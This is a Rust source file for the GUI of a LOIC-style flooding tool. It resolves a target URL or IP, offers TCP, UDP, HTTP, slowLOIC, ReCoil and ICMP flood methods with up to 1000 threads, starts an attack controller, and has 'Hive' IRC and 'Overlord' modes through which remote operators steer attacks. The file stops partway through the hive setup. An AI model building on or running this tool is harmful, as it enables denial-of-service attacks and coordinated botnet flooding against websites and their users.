use std::collections::HashMap;
use std::fs;
use std::net::{IpAddr, SocketAddr, ToSocketAddrs};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{mpsc, Arc};
use std::time::{Duration, Instant};

use crate::loic::engine::{AttackController, Config, Protocol, Snapshot};
use crate::common::{parse_int_range, percent_decode, percent_encode, random_string};
use crate::loic::irc::{self, IrcEvent};
use crate::loic::overlord;
use crate::win32 as w;

const ID_LOCK_URL: i32 = 101;
const ID_URL: i32 = 102;
const ID_LOCK_IP: i32 = 103;
const ID_IP: i32 = 104;
const ID_TARGET: i32 = 105;
const ID_TIMEOUT: i32 = 106;
const ID_SUBSITE: i32 = 107;
const ID_DATA: i32 = 108;
const ID_PORT: i32 = 109;
const ID_METHOD: i32 = 110;
const ID_THREADS: i32 = 111;
const ID_SPEED: i32 = 112;
const ID_SLSP: i32 = 113;
const ID_WAIT: i32 = 114;
const ID_RANDOM: i32 = 115;
const ID_MSGRANDOM: i32 = 116;
const ID_USEGET: i32 = 117;
const ID_USEGZIP: i32 = 118;
const ID_ATTACK: i32 = 119;
const ID_HIVE_ON: i32 = 120;
const ID_HIVE_OFF: i32 = 121;
const ID_IRC_STATUS: i32 = 122;
const ID_OL_ON: i32 = 123;
const ID_OL_STATUS: i32 = 125;
const ID_STAT_IDLE: i32 = 126;
const ID_STAT_CONNECTING: i32 = 127;
const ID_STAT_REQUESTING: i32 = 128;
const ID_STAT_DOWNLOADING: i32 = 129;
const ID_STAT_DOWNLOADED: i32 = 130;
const ID_STAT_REQUESTED: i32 = 131;
const ID_STAT_FAILED: i32 = 132;
const ID_HIVE_SERVER: i32 = 140;
const ID_HIVE_PORT: i32 = 141;
const ID_HIVE_CHANNEL: i32 = 142;
const ID_OL_URL: i32 = 143;
const ID_OL_TIME: i32 = 144;
const ID_OL_UP: i32 = 145;
const ID_SPEED_LABEL: i32 = 146;
const ID_SEP_OPTIONS: i32 = 147;
const ID_SEP_STATUS: i32 = 148;

const ID_TIMER: usize = 1;
const ATTACK_TEXT: &str = "IMMA CHARGIN MAH LAZER";
const STOP_TEXT: &str = "Stop flooding";
const KONAMI: [w::WPARAM; 11] = [
    w::VK_UP, w::VK_UP, w::VK_DOWN, w::VK_DOWN, w::VK_LEFT, w::VK_RIGHT,
    w::VK_LEFT, w::VK_RIGHT, w::VK_B, w::VK_A, w::VK_RETURN,
];

const METHODS: [&str; 6] = ["TCP", "UDP", "HTTP", "ReCoil", "slowLOIC", "ICMP"];

const BANNER_W: i32 = 184;
const BANNER_H: i32 = 463;
const BANNER_RAW: &[u8] = include_bytes!("../assets/loic_banner.raw");
const ICON_ICO: &[u8] = include_bytes!("../assets/loic.ico");
const EULA_TEXT: &str = include_str!("../assets/eula.txt");

fn icon_entry(index: usize) -> (usize, usize) {
    let count = u16::from_le_bytes([ICON_ICO[4], ICON_ICO[5]]) as usize;
    let idx = index.min(count.saturating_sub(1));
    let base = 6 + idx * 16;
    let size = u32::from_le_bytes([
        ICON_ICO[base + 8],
        ICON_ICO[base + 9],
        ICON_ICO[base + 10],
        ICON_ICO[base + 11],
    ]) as usize;
    let off = u32::from_le_bytes([
        ICON_ICO[base + 12],
        ICON_ICO[base + 13],
        ICON_ICO[base + 14],
        ICON_ICO[base + 15],
    ]) as usize;
    (off, size)
}

fn load_icon(index: usize) -> isize {
    let (off, size) = icon_entry(index);
    if off >= ICON_ICO.len() || off + size > ICON_ICO.len() {
        return 0;
    }
    unsafe {
        w::CreateIconFromResourceEx(
            ICON_ICO[off..].as_ptr(),
            size as u32,
            1,
            0x00030000,
            0,
            0,
            0,
        )
    }
}

fn is_edit_id(id: i32) -> bool {
    matches!(
        id,
        ID_URL
            | ID_IP
            | ID_TIMEOUT
            | ID_SUBSITE
            | ID_DATA
            | ID_PORT
            | ID_THREADS
            | ID_SLSP
            | ID_HIVE_SERVER
            | ID_HIVE_PORT
            | ID_HIVE_CHANNEL
            | ID_OL_URL
            | ID_OL_TIME
    )
}

struct OverlordRuntime {
    enabled: bool,
    interval_ms: u64,
    last_fetch: Option<Instant>,
    rx: Option<mpsc::Receiver<Result<Vec<(String, String)>, String>>>,
}

struct App {
    hwnd: isize,
    controls: HashMap<i32, isize>,
    bg_brush: isize,
    edit_brush: isize,
    btn_brush: isize,
    azure_brush: isize,
    blue_brush: isize,
    shadow_brush: isize,
    highlight_brush: isize,
    btn_shadow_brush: isize,
    black_brush: isize,
    font_label: isize,
    font_attack: isize,
    font_target: isize,
    target_ip: String,
    target_host: String,
    konami_unlocked: bool,
    konami_pos: usize,
    attack: Option<AttackController>,
    irc: Option<irc::IrcHandle>,
    overlord: OverlordRuntime,
    last_stats: Snapshot,
}

fn ctrl(app: &App, id: i32) -> isize {
    *app.controls.get(&id).unwrap_or(&0)
}

fn fill_rect(hdc: isize, x: i32, y: i32, cw: i32, ch: i32, brush: isize) {
    let rc = w::RECT {
        left: x,
        top: y,
        right: x + cw,
        bottom: y + ch,
    };
    unsafe {
        w::FillRect(hdc, &rc, brush);
    }
}

struct Builder {
    inst: isize,
    controls: HashMap<i32, isize>,
}

impl Builder {
    fn add_ex(
        &mut self,
        parent: isize,
        class: &str,
        text: &str,
        style: u32,
        exstyle: u32,
        id: i32,
        x: i32,
        y: i32,
        cw: i32,
        ch: i32,
        font: isize,
    ) -> isize {
        let cls = w::wide(class);
        let txt = w::wide(text);
        let h = unsafe {
            w::CreateWindowExW(
                exstyle,
                cls.as_ptr(),
                txt.as_ptr(),
                w::WS_CHILD | w::WS_VISIBLE | style,
                x,
                y,
                cw,
                ch,
                parent,
                id as isize,
                self.inst,
                std::ptr::null_mut(),
            )
        };
        if font != 0 {
            unsafe {
                w::SendMessageW(h, w::WM_SETFONT, font as w::WPARAM, 1);
            }
        }
        if id != 0 {
            self.controls.insert(id, h);
        }
        h
    }

    fn add(
        &mut self,
        parent: isize,
        class: &str,
        text: &str,
        style: u32,
        id: i32,
        x: i32,
        y: i32,
        cw: i32,
        ch: i32,
        font: isize,
    ) -> isize {
        self.add_ex(parent, class, text, style, 0, id, x, y, cw, ch, font)
    }

    fn group(
        &mut self,
        parent: isize,
        text: &str,
        exstyle: u32,
        id: i32,
        x: i32,
        y: i32,
        cw: i32,
        ch: i32,
    ) -> isize {
        self.add_ex(
            parent,
            "LOIC_GROUPBOX",
            text,
            0,
            exstyle,
            id,
            x,
            y,
            cw,
            ch,
            0,
        )
    }
}

fn draw_button(app: &App, dis: &w::DRAWITEMSTRUCT) {
    let id = dis.CtlID as i32;
    let hdc = dis.hDC;
    let rc = dis.rcItem;
    let cw = rc.right - rc.left;
    let ch = rc.bottom - rc.top;
    unsafe {
        w::FillRect(hdc, &rc, app.btn_brush);
        // Outer black 1px frame.
        let black = w::CreateSolidBrush(w::rgb(0, 0, 0));
        let mut top = w::RECT { left: rc.left, top: rc.top, right: rc.right, bottom: rc.top + 1 };
        let mut bottom = w::RECT { left: rc.left, top: rc.bottom - 1, right: rc.right, bottom: rc.bottom };
        let mut left = w::RECT { left: rc.left, top: rc.top, right: rc.left + 1, bottom: rc.bottom };
        let mut right = w::RECT { left: rc.right - 1, top: rc.top, right: rc.right, bottom: rc.bottom };
        w::FillRect(hdc, &top, black);
        w::FillRect(hdc, &bottom, black);
        w::FillRect(hdc, &left, black);
        w::FillRect(hdc, &right, black);
        w::DeleteObject(black);
        // Inner bevel highlight (top/left).
        let hi = w::CreateSolidBrush(w::rgb(112, 159, 207));
        top = w::RECT { left: rc.left + 1, top: rc.top + 1, right: rc.right - 1, bottom: rc.top + 2 };
        left = w::RECT { left: rc.left + 1, top: rc.top + 1, right: rc.left + 2, bottom: rc.bottom - 1 };
        w::FillRect(hdc, &top, hi);
        w::FillRect(hdc, &left, hi);
        w::DeleteObject(hi);
        // Inner shadow (bottom/right).
        let sh = w::CreateSolidBrush(w::rgb(11, 21, 32));
        bottom = w::RECT { left: rc.left + 1, top: rc.bottom - 3, right: rc.right - 1, bottom: rc.bottom - 1 };
        right = w::RECT { left: rc.right - 3, top: rc.top + 1, right: rc.right - 1, bottom: rc.bottom - 1 };
        let _ = (cw, ch);
        w::FillRect(hdc, &bottom, sh);
        w::FillRect(hdc, &right, sh);
        w::DeleteObject(sh);
        // Text.
        let font = if id == ID_ATTACK { app.font_attack } else { app.font_label };
        w::SelectObject(hdc, font);
        w::SetBkMode(hdc, w::TRANSPARENT);
        w::SetTextColor(hdc, w::rgb(240, 255, 255));
        let mut text = w::window_text(dis.hwndItem);
        if text.is_empty() {
            text = w::window_text(dis.hwndItem);
        }
        let u: Vec<u16> = text.encode_utf16().collect();
        let mut trc = w::RECT {
            left: rc.left + 2,
            top: rc.top,
            right: rc.right - 2,
            bottom: rc.bottom,
        };
        w::DrawTextW(
            hdc,
            u.as_ptr(),
            u.len() as i32,
            &mut trc,
            w::DT_CENTER | w::DT_VCENTER | w::DT_SINGLELINE,
        );
    }
}

fn combo_item_text(hwnd: isize, idx: isize) -> String {
    unsafe {
        let len = w::SendMessageW(hwnd, w::CB_GETLBTEXTLEN, idx as w::WPARAM, 0);
        if len < 0 {
            return String::new();
        }
        let mut buf = vec![0u16; len as usize + 1];
        w::SendMessageW(
            hwnd,
            w::CB_GETLBTEXT,
            idx as w::WPARAM,
            buf.as_mut_ptr() as w::LPARAM,
        );
        String::from_utf16_lossy(&buf[..len as usize])
    }
}

fn draw_combo(app: &App, dis: &w::DRAWITEMSTRUCT) {
    let hdc = dis.hDC;
    let rc = dis.rcItem;
    let hwnd = dis.hwndItem;
    let is_selection = dis.itemID == u32::MAX;
    let idx: isize = if is_selection {
        w::combo_selection(hwnd)
    } else {
        dis.itemID as isize
    };
    let text = if idx >= 0 {
        combo_item_text(hwnd, idx)
    } else {
        String::new()
    };
    unsafe {
        let mut fill = app.edit_brush;
        if !is_selection && (dis.itemState & 1) != 0 {
            fill = app.btn_brush;
        }
        w::FillRect(hdc, &rc, fill);
        w::SelectObject(hdc, app.font_label);
        w::SetBkMode(hdc, w::TRANSPARENT);
        w::SetTextColor(hdc, w::rgb(240, 255, 255));
        let u: Vec<u16> = text.encode_utf16().collect();
        let mut trc = w::RECT {
            left: rc.left + 5,
            top: rc.top,
            right: rc.right - 18,
            bottom: rc.bottom,
        };
        let fmt = if is_selection {
            w::DT_LEFT | w::DT_VCENTER | w::DT_SINGLELINE
        } else {
            w::DT_LEFT | w::DT_VCENTER | w::DT_SINGLELINE
        };
        w::DrawTextW(hdc, u.as_ptr(), u.len() as i32, &mut trc, fmt);
        let _ = fill;
    }
}

fn color_ctl(app: &App, hdc: isize, ctl: isize) -> isize {
    let id = unsafe { w::GetDlgCtrlID(ctl) };
    if is_edit_id(id) {
        unsafe {
            w::SetBkColor(hdc, w::rgb(24, 48, 64));
            w::SetTextColor(hdc, w::rgb(240, 255, 255));
        }
        return app.edit_brush;
    }
    if id == ID_SEP_OPTIONS || id == ID_SEP_STATUS {
        unsafe {
            w::SetBkColor(hdc, w::rgb(240, 255, 255));
            w::SetTextColor(hdc, w::rgb(240, 255, 255));
        }
        return app.azure_brush;
    }
    if id == ID_METHOD {
        unsafe {
            w::SetBkColor(hdc, w::rgb(24, 48, 64));
            w::SetTextColor(hdc, w::rgb(240, 255, 255));
        }
        return app.edit_brush;
    }
    let enabled = unsafe { w::IsWindowEnabled(ctl) } != 0;
    unsafe {
        w::SetBkColor(hdc, w::rgb(12, 24, 32));
        w::SetBkMode(hdc, w::TRANSPARENT);
        if enabled {
            w::SetTextColor(hdc, w::rgb(173, 216, 230));
        } else {
            w::SetTextColor(hdc, w::rgb(150, 150, 150));
        }
    }
    app.bg_brush
}

unsafe extern "system" fn transparent_label_proc(
    hwnd: isize,
    msg: u32,
    wparam: w::WPARAM,
    lparam: w::LPARAM,
) -> w::LRESULT {
    let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
    match msg {
        w::WM_PAINT => {
            if ptr == 0 {
                return w::DefWindowProcW(hwnd, msg, wparam, lparam);
            }
            let app = &*(ptr as *const App);
            let mut ps: w::PAINTSTRUCT = std::mem::zeroed();
            let hdc = w::BeginPaint(hwnd, &mut ps);
            let mut rc: w::RECT = std::mem::zeroed();
            w::GetClientRect(hwnd, &mut rc);
            w::SelectObject(hdc, app.font_label);
            w::SetBkMode(hdc, w::TRANSPARENT);
            w::SetTextColor(hdc, w::rgb(173, 216, 230));
            let label: Vec<u16> = w::window_text(hwnd).encode_utf16().collect();
            w::DrawTextW(
                hdc,
                label.as_ptr(),
                label.len() as i32,
                &mut rc,
                w::DT_CENTER | w::DT_VCENTER | w::DT_SINGLELINE,
            );
            w::EndPaint(hwnd, &ps);
            0
        }
        w::WM_ERASEBKGND => 1,
        w::WM_NCHITTEST => w::HTTRANSPARENT,
        _ => w::DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}

unsafe extern "system" fn group_proc(
    hwnd: isize,
    msg: u32,
    wparam: w::WPARAM,
    lparam: w::LPARAM,
) -> w::LRESULT {
    match msg {
        w::WM_PAINT => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            let mut ps: w::PAINTSTRUCT = std::mem::zeroed();
            let hdc = w::BeginPaint(hwnd, &mut ps);
            if ptr == 0 {
                w::EndPaint(hwnd, &ps);
                return 0;
            }
            let app = &*(ptr as *const App);
            let mut rc: w::RECT = std::mem::zeroed();
            w::GetClientRect(hwnd, &mut rc);
            let cw = rc.right;
            let ch = rc.bottom;
            w::FillRect(hdc, &rc, app.bg_brush);
            // Etched border: dark shadow line outside, blue line inside.
            let mut r = w::RECT { left: 0, top: 5, right: cw, bottom: ch };
            // Draw border lines except where caption sits.
            let caption = w::window_text(hwnd);
            let font = app.font_label;
            w::SelectObject(hdc, font);
            let cap_u: Vec<u16> = caption.encode_utf16().collect();
            let mut cap_size = w::SIZE { cx: 0, cy: 0 };
            w::GetTextExtentPoint32W(hdc, cap_u.as_ptr(), cap_u.len() as i32, &mut cap_size);
            let cap_start = 9;
            let cap_end = cap_start + cap_size.cx + 4;
            // shadow border (offset 0) and blue border (offset 1), top line interrupted by caption.
            let shadow = app.shadow_brush;
            let blue = app.blue_brush;
            // left / right (top at y=5, full height)
            w::FillRect(hdc, &w::RECT { left: 0, top: 5, right: 1, bottom: ch - 1 }, shadow);
            w::FillRect(hdc, &w::RECT { left: cw - 1, top: 5, right: cw, bottom: ch - 1 }, shadow);
            w::FillRect(hdc, &w::RECT { left: 1, top: 6, right: 2, bottom: ch - 2 }, blue);
            w::FillRect(hdc, &w::RECT { left: cw - 2, top: 6, right: cw - 1, bottom: ch - 2 }, blue);
            // bottom
            w::FillRect(hdc, &w::RECT { left: 1, top: ch - 2, right: cw - 1, bottom: ch - 1 }, shadow);
            w::FillRect(hdc, &w::RECT { left: 1, top: ch - 1, right: cw - 1, bottom: ch }, blue);
            // top: shadow at y=5, blue at y=6; split around caption
            w::FillRect(hdc, &w::RECT { left: 0, top: 5, right: cap_start - 1, bottom: 6 }, shadow);
            w::FillRect(hdc, &w::RECT { left: cap_end + 1, top: 5, right: cw, bottom: 6 }, shadow);
            w::FillRect(hdc, &w::RECT { left: 1, top: 6, right: cap_start - 1, bottom: 7 }, blue);
            w::FillRect(hdc, &w::RECT { left: cap_end + 1, top: 6, right: cw - 1, bottom: 7 }, blue);
            // caption clear strip + text
            w::FillRect(
                hdc,
                &w::RECT { left: cap_start - 1, top: 0, right: cap_end + 1, bottom: 11 },
                app.bg_brush,
            );
            w::SetBkMode(hdc, w::TRANSPARENT);
            w::SetTextColor(hdc, w::rgb(173, 216, 230));
            w::TextOutW(hdc, cap_start, 1, cap_u.as_ptr(), cap_u.len() as i32);
            let _ = r;
            let _ = r2();
            w::EndPaint(hwnd, &ps);
            0
        }
        w::WM_ERASEBKGND => 1,
        w::WM_COMMAND | w::WM_HSCROLL | w::WM_DRAWITEM | w::WM_MEASUREITEM
        | w::WM_CTLCOLOREDIT | w::WM_CTLCOLORSTATIC | w::WM_CTLCOLORBTN
        | w::WM_CTLCOLORLISTBOX => {
            w::SendMessageW(w::GetParent(hwnd), msg, wparam, lparam)
        }
        _ => w::DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}

fn r2() {}

unsafe extern "system" fn wndproc(
    hwnd: isize,
    msg: u32,
    wparam: w::WPARAM,
    lparam: w::LPARAM,
) -> w::LRESULT {
    if msg == w::WM_KEYUP || msg == w::WM_KEYDOWN {
        let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
        if ptr != 0 {
            let app = &mut *(ptr as *mut App);
            if msg == w::WM_KEYUP {
                let vk = wparam;
                if vk == w::VK_F2 {
                    crate::shell::toggle_mode();
                    return 0;
                }
                if vk == w::VK_F10 {
                    open_ezgrab(app);
                    return 0;
                }
                if vk == w::VK_F1 {
                    open_help(app);
                    return 0;
                }
                if !app.konami_unlocked {
                    if KONAMI[app.konami_pos] == vk {
                        app.konami_pos += 1;
                        if app.konami_pos >= KONAMI.len() {
                            app.konami_pos = 0;
                            save_konami();
                            let msg_w = w::wide("Close and re-open the application to apply the changes.");
                            let cap_w = w::wide("Konami Success");
                            w::MessageBoxW(
                                hwnd,
                                msg_w.as_ptr(),
                                cap_w.as_ptr(),
                                w::MB_OK | w::MB_ICONINFORMATION,
                            );
                        }
                    } else if app.konami_pos != 0 {
                        app.konami_pos = if KONAMI[0] == vk { 1 } else { 0 };
                    }
                }
            }
            return 0;
        }
        return w::DefWindowProcW(hwnd, msg, wparam, lparam);
    }
    match msg {
        w::WM_PAINT => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            let mut ps: w::PAINTSTRUCT = std::mem::zeroed();
            let hdc = w::BeginPaint(hwnd, &mut ps);
            if ptr != 0 {
                let app = &*(ptr as *const App);
                let mut rc: w::RECT = std::mem::zeroed();
                w::GetClientRect(hwnd, &mut rc);
                w::FillRect(hdc, &rc, app.bg_brush);
                let bmi = w::BITMAPINFOHEADER {
                    biSize: std::mem::size_of::<w::BITMAPINFOHEADER>() as u32,
                    biWidth: BANNER_W,
                    biHeight: -BANNER_H,
                    biPlanes: 1,
                    biBitCount: 32,
                    biCompression: 0,
                    biSizeImage: 0,
                    biXPelsPerMeter: 0,
                    biYPelsPerMeter: 0,
                    biClrUsed: 0,
                    biClrImportant: 0,
                };
                w::StretchDIBits(
                    hdc,
                    12,
                    12,
                    BANNER_W,
                    BANNER_H - 1,
                    0,
                    0,
                    BANNER_W,
                    BANNER_H - 1,
                    BANNER_RAW.as_ptr() as *const std::ffi::c_void,
                    &bmi,
                    w::DIB_RGB_COLORS,
                    w::SRCCOPY,
                );
                // github link label over bottom of banner
                fill_rect(hdc, 22, 452, 165, 14, app.bg_brush);
                w::SelectObject(hdc, app.font_label);
                w::SetBkMode(hdc, w::TRANSPARENT);
                w::SetTextColor(hdc, w::rgb(173, 216, 230));
                let link: Vec<u16> = "github.com/NewEraCracker/LOIC".encode_utf16().collect();
                w::TextOutW(hdc, 25, 452, link.as_ptr(), link.len() as i32);
            }
            w::EndPaint(hwnd, &ps);
            0
        }
        w::WM_ERASEBKGND => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let app = &*(ptr as *const App);
                let mut rc: w::RECT = std::mem::zeroed();
                w::GetClientRect(hwnd, &mut rc);
                w::FillRect(wparam as isize, &rc, app.bg_brush);
                1
            } else {
                w::DefWindowProcW(hwnd, msg, wparam, lparam)
            }
        }
        w::WM_DRAWITEM => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 && lparam != 0 {
                let app = &*(ptr as *const App);
                let dis = &*(lparam as *const w::DRAWITEMSTRUCT);
                if dis.CtlID as i32 == ID_METHOD {
                    draw_combo(app, dis);
                } else {
                    draw_button(app, dis);
                }
                1
            } else {
                0
            }
        }
        w::WM_COMMAND => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let app = &mut *(ptr as *mut App);
                let id = (wparam & 0xFFFF) as i32;
                if crate::shell::handle_command(id) {
                    return 0;
                }
                let code = ((wparam >> 16) & 0xFFFF) as u16;
                handle_command(app, id, code);
            }
            0
        }
        w::WM_HSCROLL => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let _ = &*(ptr as *const App);
            }
            0
        }
        w::WM_CTLCOLOREDIT | w::WM_CTLCOLORSTATIC | w::WM_CTLCOLORBTN | w::WM_CTLCOLORLISTBOX => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let app = &*(ptr as *const App);
                color_ctl(app, wparam as isize, lparam as isize)
            } else {
                w::DefWindowProcW(hwnd, msg, wparam, lparam)
            }
        }
        w::WM_TIMER => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 && wparam == ID_TIMER {
                let app = &mut *(ptr as *mut App);
                on_tick(app);
            }
            0
        }
        w::WM_CLOSE => {
            let ptr = w::GetWindowLongPtrW(hwnd, w::GWLP_USERDATA);
            if ptr != 0 {
                let app = &mut *(ptr as *mut App);
                if let Some(mut a) = app.attack.take() {
                    a.stop();
                }
                if let Some(h) = app.irc.take() {
                    h.stop.store(true, Ordering::Relaxed);
                }
                app.overlord.enabled = false;
                app.overlord.rx = None;
            }
            w::DestroyWindow(hwnd);
            0
        }
        w::WM_DESTROY => {
            w::PostQuitMessage(0);
            0
        }
        _ => w::DefWindowProcW(hwnd, msg, wparam, lparam),
    }
}

fn open_help(app: &App) {
    let op = w::wide("open");
    let file = w::wide("help.chm");
    let r = unsafe {
        w::ShellExecuteW(
            app.hwnd,
            op.as_ptr(),
            file.as_ptr(),
            std::ptr::null(),
            std::ptr::null(),
            w::SW_SHOWNORMAL,
        )
    };
    if r <= 32 {
        wtf(app, "Error 404 - Help Not Found");
    }
}

fn wtf(app: &App, message: &str) {
    let m = w::wide(message);
    let c = w::wide("What the shit.");
    unsafe {
        w::MessageBoxW(app.hwnd, m.as_ptr(), c.as_ptr(), w::MB_OK);
    }
}

fn set_radio(app: &App, id: i32) {
    for rid in [ID_HIVE_OFF, ID_HIVE_ON, ID_OL_ON] {
        w::set_checked(ctrl(app, rid), rid == id);
    }
}

fn method_index(app: &App) -> usize {
    let sel = w::combo_selection(ctrl(app, ID_METHOD));
    if sel < 0 {
        0
    } else {
        sel as usize
    }
}

fn update_controls_for_method(app: &App, idx: usize) {
    let set = |id: i32, on: bool| {
        w::EnableWindow(ctrl(app, id), if on { 1 } else { 0 });
    };
    set(ID_MSGRANDOM, idx <= 1 || idx == 5);
    set(ID_DATA, idx <= 1);
    set(ID_RANDOM, idx >= 2 && idx != 5);
    set(ID_SUBSITE, idx >= 2 && idx != 5);
    set(ID_SLSP, idx >= 3);
    set(ID_USEGZIP, idx >= 2 && idx != 5);
    set(ID_WAIT, idx != 4 && idx != 5);
    set(ID_USEGET, idx == 2 || idx == 4);
}

fn lock_controls(app: &App, locked: bool) {
    let enable = if locked { 0 } else { 1 };
    for id in [
        ID_USEGZIP,
        ID_USEGET,
        ID_MSGRANDOM,
        ID_RANDOM,
        ID_METHOD,
        ID_WAIT,
        ID_SLSP,
    ] {
        w::EnableWindow(ctrl(app, id), enable);
    }
    if !locked {
        update_controls_for_method(app, method_index(app));
    }
}

fn handle_command(app: &mut App, id: i32, code: u16) {
    match id {
        ID_METHOD => {
            if code == w::CBN_SELCHANGE {
                update_controls_for_method(app, method_index(app));
            }
        }
        ID_ATTACK => {
            if code == w::BN_CLICKED {
                on_attack_click(app);
            }
        }
        ID_LOCK_URL => {
            if code == w::BN_CLICKED {
                lock_on_url(app, false);
            }
        }
        ID_LOCK_IP => {
            if code == w::BN_CLICKED {
                lock_on_ip(app, false);
            }
        }
        ID_HIVE_ON => {
            if code == w::BN_CLICKED {
                if w::is_checked(ctrl(app, ID_HIVE_ON)) {
                    start_hive(app);
                }
            }
        }
        ID_HIVE_OFF => {
            if code == w::BN_CLICKED {
                stop_hive(app);
                if !w::is_checked(ctrl(app, ID_OL_ON)) {
                    stop_overlord(app);
                }
            }
        }
        ID_OL_ON => {
            if code == w::BN_CLICKED {
                if w::is_checked(ctrl(app, ID_OL_ON)) {
                    start_overlord(app);
                }
            }
        }
        _ => {}
    }
}

fn on_attack_click(app: &mut App) {
    if app.attack.is_some() {
        if let Some(mut a) = app.attack.take() {
            a.stop();
        }
        w::set_window_text(ctrl(app, ID_ATTACK), ATTACK_TEXT);
        lock_controls(app, false);
        return;
    }
    match read_config(app) {
        Err(msg) => wtf(app, &msg),
        Ok(cfg) => {
            w::set_window_text(ctrl(app, ID_ATTACK), STOP_TEXT);
            lock_controls(app, true);
            app.attack = Some(AttackController::start(cfg));
        }
    }
}

fn read_config(app: &App) -> Result<Config, String> {
    let port_s = w::window_text(ctrl(app, ID_PORT));
    let port = parse_int_range(&port_s, 0, 65535)
        .ok_or_else(|| "I don't think ports are supposed to be written like THAT.".to_string())?;
    let max_threads = if app.konami_unlocked { 1337 } else { 1000 };
    let threads_s = w::window_text(ctrl(app, ID_THREADS));
    let threads = parse_int_range(&threads_s, 1, max_threads).ok_or_else(|| {
        "What on earth made you put THAT in the threads field?".to_string()
    })?;
    let target_text = w::window_text(ctrl(app, ID_TARGET));
    if app.target_ip.is_empty()
        || app.target_host.is_empty()
        || target_text == "N O N E !"
    {
        return Err("Select a target.".into());
    }
    let idx = method_index(app);
    let method_name = METHODS.get(idx).copied().unwrap_or("None");
    let protocol = Protocol::parse(method_name);
    if protocol == Protocol::None {
        return Err("Select a proper attack method.".into());
    }
    let data = w::window_text(ctrl(app, ID_DATA))
        .replace("\\r", "\r")
        .replace("\\n", "\n");
    if data.is_empty() && (protocol == Protocol::Tcp || protocol == Protocol::Udp) {
        return Err(
            "Gonna spam with no contents? You're a wise fellow, aren't ya? o.O".into(),
        );
    }
    let subsite = w::window_text(ctrl(app, ID_SUBSITE));
    let needs_subsite =
        matches!(protocol, Protocol::Http | Protocol::SlowLoic | Protocol::ReCoil);
    if needs_subsite && !subsite.starts_with('/') {
        return Err("You have to enter a subsite (for example \"/\")".into());
    }
    let timeout_s = w::window_text(ctrl(app, ID_TIMEOUT));
    let mut timeout = timeout_s.trim().parse::<i64>().unwrap_or(0);
    if timeout < 1 {
        return Err("What's up with something like that in the timeout box? =S".into());
    }
    if timeout > 999 {
        timeout = 30;
        w::set_window_text(ctrl(app, ID_TIMEOUT), "30");
    }
    let wait = w::is_checked(ctrl(app, ID_WAIT));
    let slsp_s = w::window_text(ctrl(app, ID_SLSP));
    let slsp = if matches!(
        protocol,
        Protocol::SlowLoic | Protocol::ReCoil | Protocol::Icmp
    ) {
        let v = slsp_s.trim().parse::<i64>().unwrap_or(0);
        if v < 1 {
            return Err("A number is fine too!".into());
        }
        v as usize
    } else {
        slsp_s.trim().parse::<usize>().unwrap_or(25)
    };
    let delay = w::trackbar_pos(ctrl(app, ID_SPEED));
    Ok(Config {
        target_ip: app.target_ip.clone(),
        target_host: app.target_host.clone(),
        port: port as u16,
        protocol,
        threads: threads as usize,
        delay,
        timeout: timeout as u32,
        subsite,
        data,
        wait_reply: wait,
        random_sub: w::is_checked(ctrl(app, ID_RANDOM)),
        random_msg: w::is_checked(ctrl(app, ID_MSGRANDOM)),
        use_get: w::is_checked(ctrl(app, ID_USEGET)),
        gzip: w::is_checked(ctrl(app, ID_USEGZIP)),
        socks_per_thread: slsp.max(1),
        ..Config::default()
    })
}

fn lock_on_ip(app: &mut App, silent: bool) {
    let raw = w::window_text(ctrl(app, ID_IP));
    let tip = raw.trim().to_ascii_lowercase();
    if tip.is_empty() {
        if !silent {
            wtf(app, "I think you forgot the IP.");
        }
        return;
    }
    match tip.parse::<IpAddr>() {
        Ok(ip) => {
            let s = ip.to_string();
            w::set_window_text(ctrl(app, ID_TARGET), &s);
            app.target_ip = s.clone();
            app.target_host = if s.contains(':') {
                format!("[{}]", s.trim_matches(['[', ']']))
            } else {
                s
            };
        }
        Err(_) => {
            if !silent {
                wtf(app, "I don't think an IP is supposed to be written like THAT.");
            }
        }
    }
}

fn lock_on_url(app: &mut App, silent: bool) {
    let raw = w::window_text(ctrl(app, ID_URL));
    let mut turl = raw.trim().to_ascii_lowercase();
    if turl.is_empty() {
        if !silent {
            wtf(app, "A URL is fine too...");
        }
        return;
    }
    if !turl.contains("://") {
        turl = format!("http://{}", turl);
    }
    let after_scheme = match turl.split_once("://") {
        Some((_, r)) => r,
        None => {
            if !silent {
                wtf(app, "I don't think a URL is supposed to be written like THAT.");
            }
            return;
        }
    };
    let host = after_scheme
        .split(['/', ':', '?', '#'])
        .next()
        .unwrap_or("")
        .to_string();
    if host.is_empty() {
        if !silent {
            wtf(app, "I don't think a URL is supposed to be written like THAT.");
        }
        return;
    }
    let addrs: Vec<SocketAddr> = match (host.as_str(), 0u16).to_socket_addrs() {
        Ok(iter) => iter.collect(),
        Err(_) => Vec::new(),
    };
    if addrs.is_empty() {
        if !silent {
            wtf(app, "The URL you entered does not resolve to an IP!");
        }
        return;
    }
    let pick = addrs[(crate::common::random_u64() % addrs.len() as u64) as usize];
    let ip = pick.ip().to_string();
    w::set_window_text(ctrl(app, ID_TARGET), &ip);
    w::set_window_text(ctrl(app, ID_URL), &host);
    app.target_ip = ip;
    app.target_host = host;
}

fn start_hive(app: &mut App) {
    let server = w::window_text(ctrl(app, ID_HIVE_SERVER));
    let port_s = w::window_text(ctrl(app, ID_HIVE_PORT));
    let channel = w::window_text(ctrl(app, ID_HIVE_CHANNEL));
    let mut ok = !server.is_empty() && !channel.is_empty();
    let port: u16 = port_s.trim().parse().unwrap_or(6667);
    if ok {
